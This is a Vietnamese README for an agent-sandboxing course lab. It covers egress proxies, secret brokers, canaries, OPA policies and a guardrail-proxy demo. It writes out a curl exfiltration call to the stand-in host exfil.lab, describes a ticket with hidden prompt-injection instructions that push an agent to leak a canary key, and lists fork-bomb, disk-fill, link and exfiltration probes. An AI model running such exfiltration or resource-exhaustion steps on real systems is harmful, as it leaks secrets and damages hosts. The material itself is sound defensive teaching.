# Agent Sandboxing & Safe Execution

## Cấu trúc

| Thư mục / file | Phần trong slide | Nội dung |
|---|---|---|
| `sandbox/runner.py` | 01 · Confinement | Chạy script không tin cậy bằng `docker run --runtime=runsc` với đủ cờ: không network, root read-only, drop capability, giới hạn PIDs/RAM/CPU, timeout và `docker kill` khi quá giờ |
| `sandbox/gvisor.sh` | 01 · gVisor hay microVM | Cài gVisor làm runtime của Docker và kiểm chứng (`uname -r` → 4.4.0, `dmesg` → "Starting gVisor...") |
| `egress/egress_proxy.py` | 02 · Default-deny egress | Egress proxy tối giản (CONNECT): deny thắng allow, không khớp → 403, log JSON mỗi quyết định |
| `egress/networkpolicy.yaml` | 02 · Default-deny egress | NetworkPolicy Kubernetes: chặn mọi egress của pod sandbox, chỉ cho tới egress proxy; cố ý không mở DNS |
| `egress/srt-settings.json` | 02 · sandbox-runtime | File cấu hình srt trên slide (wildcard + `deniedDomains`, `denyRead`, `denyWrite`) |
| `egress/sanitize.py` | 02 · Kênh exfiltration | Lọc output: chặn ảnh Markdown tới host lạ, link kiểu tham chiếu (EchoLeak), che secret/canary |
| `secrets/broker.py` | 02 · Secrets ngoài sandbox | Broker: duyệt từng action theo session rồi mới gắn credential thật; mọi method đi qua cùng một cửa |
| `secrets/canary.py` | 02 · Canary secret | Sinh canary (`new`) và quét log (`scan`, exit 1 nếu thấy) |
| `policy/egress.rego` + `egress_test.rego` | 03 · Rego, opa test | Allowlist egress và 6 test: allow, deny, fail-closed, method, bẫy tiền tố, reason |
| `policy/tools.rego` + `tools_test.rego` | 03 · Policy as code | Quyền tool-call (đọc/ghi file, HTTP) dùng lại allowlist egress; 7 test |
| `policy/pep.py` | 03 · PDP / PEP | PEP gọi OPA REST API; mọi lỗi đều ra deny (fail-closed) |
| `.github/workflows/policy.yml` | 03 · Coverage, CI | CI: `opa check`, `opa test -v`, xuất coverage JSON |
| `probes/probes.py`, `run_probes.py` | 04 · Năm probe | Fork bomb, disk fill, symlink, hard link, exfiltration — có giới hạn, an toàn khi lỡ chạy ngoài sandbox |
| `probes/asr.py` | 04 · ASR | Tính ASR + benign success; cảnh báo khi ASR 0% mà benign cũng 0% (deny-everything) |
| `lab/` | Lab 24 | Cấu hình srt, ticket mẫu (có chỉ dẫn ẩn), script Qwen3 → srt, listener, task hợp lệ, script kiểm tra |
| `workspace/data/shipments.csv` | Lab 24 | Dữ liệu vận đơn mẫu của LogiX-VN |
| `docker-compose.yml` | Demo · Agent vs. Infra | Hai tầng: `evolving-agent` chỉ ở mạng `internal: true`, root read-only, chỉ ghi được `/workspace/src`; `guardrail-proxy` giữ manifest (mount `:ro`) và là đường duy nhất ra internet |
| `infra/guardrail_proxy.py`, `infra/capability_manifest.yaml` | Demo · Agent vs. Infra | Proxy FastAPI `POST /execute_tool`: kiểm tra lần lượt budget breaker (429), capability manifest (403), allowlist domain cho `http_get` (403) |
| `agent_workspace/evolving_agent.py` | Demo · Agent vs. Infra | Năm kịch bản: gọi hợp lệ, tool không được cấp, domain lạ, gọi thẳng internet bỏ qua proxy, vượt budget |
| `kich_ban_demo.md` | Demo · Agent vs. Infra | Lệnh chạy demo từng bước, kể cả kịch bản "vùng ghi vs. vùng bảo vệ" |

## Chuẩn bị

Mọi lệnh chạy từ thư mục gốc của repo.

```bash
npm install -g @anthropic-ai/sandbox-runtime     # lệnh srt; Linux cần thêm bubblewrap, socat
# OPA: cài theo https://www.openpolicyagent.org/docs — PIN version khi dạy
bash lab/setup.sh                                 # tạo file mồi, canary, kiểm tra công cụ
echo "127.0.0.1 exfil.lab" | sudo tee -a /etc/hosts
```

## Lab 24 từng phần

**Phần 1 · Sandboxed script runner**

```bash
python lab/run_lab.py --model models/<file-qwen3>.gguf --ticket lab/tickets/ticket-benign.txt
bash lab/check_part1.sh lab/srt.json              # 3/3 phải "bị chặn"
```

**Phần 2 · Seeded exfiltration** — luôn làm đối chứng dương trước

```bash
python3 lab/listener.py 8099 | tee listener.log                    # terminal A
curl -s -X POST http://exfil.lab:8099/collect -d ping              # B: NGOÀI sandbox → listener có 1 dòng
export LOGIX_API_KEY=$(grep -o 'LOGIX_CANARY_[0-9a-f]*' workspace/.env)
srt --settings lab/srt-allow.json python3 lab/samples/seeded_exfil.py
python3 secrets/canary.py scan listener.log                        # kỳ vọng: "OK: không thấy canary"
```

`lab/samples/seeded_exfil.py` làm đúng việc mà chỉ dẫn ẩn trong `ticket-4821.txt` xúi giục, để phần 2
không phụ thuộc vào việc model có nghe theo hay không. Nó chỉ gửi canary giả tới listener local.

**Phần 3 · Policy test as proof**

```bash
opa test ./policy -v
opa test ./policy --coverage --format=json > coverage.json
opa run --server --addr 127.0.0.1:8181 ./policy &   python3 policy/pep.py
```

Thử phá: xóa dòng `default allow := false` trong `policy/egress.rego` → `test_deny_missing_host` phải đỏ.

**Phần 4 · Mini red-team**

```bash
srt --settings lab/srt-allow.json python3 probes/run_probes.py "$LOGIX_API_KEY" > probes.json
python3 lab/benign_check.py --settings lab/srt-allow.json > benign.json
python3 probes/asr.py probes.json benign.json
```

Lưu ý quan trọng: sandbox-runtime **không giới hạn tài nguyên**. Chỉ chạy srt thì `fork_bomb` và `disk_fill`
sẽ lọt — đó là residual risk thật, ghi vào bảng layer-by-attack. Giới hạn tài nguyên đến từ container/cgroup
(`sandbox/runner.py`). Probe `hard_link` cũng có thể lọt: đây là giới hạn srt tự công bố.

## Demo · Agent vs. Infra (Docker Compose)

Agent không cầm API key, không đọc được manifest, không có đường ra internet; mọi tool call phải đi qua
`guardrail-proxy` ở tầng infra. Chi tiết từng lệnh nằm trong `kich_ban_demo.md`.

```bash
docker compose up --build -d
docker compose logs -f guardrail-proxy                           # terminal riêng: xem request đi qua proxy
docker compose exec evolving-agent python evolving_agent.py
docker compose exec evolving-agent sh -c 'touch /tmp/hacked.txt' # Read-only file system
docker compose exec evolving-agent ls /etc/infra/capability_manifest.yaml   # No such file or directory
docker compose down
```

Kết quả mong đợi của `evolving_agent.py`:

| Kịch bản | Kết quả |
|---|---|
| 1. `http_get` tới `pypi.org` | 200, `remaining_calls: 2` |
| 2. Tool `exec_shell` | 403 `CAPABILITY_DENIED` |
| 3. `http_get` tới `evil-site.com` | 403 `ALLOWLIST_DENIED` |
| 4. Gọi thẳng `https://pypi.org` không qua proxy | `ConnectionError` (mạng `internal: true`) |
| 5. Bốn lần `http_get` hợp lệ | Hai lần đầu 200, hai lần sau 429 `BUDGET_BREAKER` |

Lưu ý khi dạy:

- Bộ đếm budget nằm trong RAM của proxy và không tự reset. Chạy lại `evolving_agent.py` lần hai thì ngay
  kịch bản 1 đã ra 429. Reset bằng `docker compose restart guardrail-proxy`.
- Kịch bản 2 và 3 bị từ chối trước khi trừ budget, nên chỉ lệnh hợp lệ mới tốn lượt.
- `agent_workspace/` được bind mount `:rw`, nên bước "agent tự sửa code" trong `kich_ban_demo.md` ghi thật
  vào `agent_workspace/evolving_agent.py` trên máy host. Xóa dòng `# self-modified` ở cuối file sau buổi demo.
- Proxy chỉ kiểm tra quyền rồi trả `success`, chưa thực thi tool thật.

## Đã kiểm thử những gì

| Thành phần | Trạng thái |
|---|---|
| `egress_proxy.py` | Đã chạy: host lạ → 403, `upload.logix.local` → 403 (deny thắng), tunnel tới đích được phép hoạt động |
| `broker.py` | Đã chạy với upstream giả: action được phép nhận đúng token thật; sai path, sai method, thiếu session → 403 |
| `sanitize.py`, `canary.py` | Đã chạy unit test |
| `listener.py`, `probes/*`, `asr.py`, `benign_check.py`, `seeded_exfil.py` | Đã chạy ngoài sandbox (đối chứng): năm probe đều báo LEAKED như kỳ vọng; ghi vào `/dev/full` báo blocked |
| `pep.py` | Đã chạy khi OPA không chạy: mọi yêu cầu ra deny (fail-closed) |
| Demo Docker Compose | Đã chạy (Docker 28.3, Compose 2.38): năm kịch bản ra đúng bảng trên; `touch /tmp` bị read-only; manifest không có trong container agent. Chưa chạy bước "agent tự sửa code" |
| YAML, JSON, shell | Đã kiểm tra cú pháp |
| `policy/*.rego` | **Chưa chạy bằng OPA** (môi trường soạn không có OPA). Hãy chạy `opa test ./policy -v` trước buổi dạy |
| `runner.py`, `gvisor.sh`, `run_lab.py`, `check_part1.sh`, chạy thật trong srt | **Chưa chạy** (cần Docker + gVisor, srt, model GGUF trên máy thật) |

Mọi tên miền (`api.logix.local`, `exfil.lab`), image `logix/runner:1.4` và secret đều là giả lập cho lab.
